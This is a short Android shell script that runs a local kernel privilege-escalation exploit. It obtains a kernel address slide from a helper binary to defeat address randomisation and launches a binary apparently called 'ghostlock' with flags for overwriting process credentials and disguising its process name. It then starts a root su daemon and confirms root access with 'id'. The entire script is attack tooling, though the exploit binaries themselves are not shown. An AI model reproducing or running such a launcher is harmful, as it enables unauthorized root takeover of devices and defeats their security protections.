#!/system/bin/sh
# run_short.sh — 不做 KS_PERM 的短版：只 root → KS_SUD → sudaemon → rootstage
set -u
DIR=${RD_DIR:-/data/local/tmp/root-debug}
cd "$DIR" || exit 1
SLIDE=${SLIDE:-}
if [ -z "$SLIDE" ] && [ -x /data/local/tmp/pslide3 ]; then
    SLIDE=$(/data/local/tmp/pslide3 2>/dev/null | sed -n 's/.*best=0x\([0-9a-fA-F]*\).*/0x\1/p' | head -1)
fi
[ -z "$SLIDE" ] && { echo "!! no slide"; exit 1; }
echo "slide=$SLIDE"
rm -f "$DIR/sel.log"
( KS_LIVE=1 KS_PARK=1 KS_RPT=1 KS_NOMO=1 KS_SLIDE=$SLIDE KS_CREDSTAMP=1 KS_CRED=1 \
  KS_COMM=ghostloc KS_MISC1=1 KS_FIN_MIN=1 KS_SUD=1 KS_SU=$DIR/sudaemon \
  "$DIR/ghostlock" 0xFFFFFFE000000000 0xFFFFFFF000000000 >"$DIR/sel.log" 2>&1 ) &
for i in $(seq 1 180); do
    if grep -q "@rootd" /proc/net/unix 2>/dev/null; then echo "su daemon up"; break; fi
    sleep 1
done
"$DIR/sudaemon" -c "id"
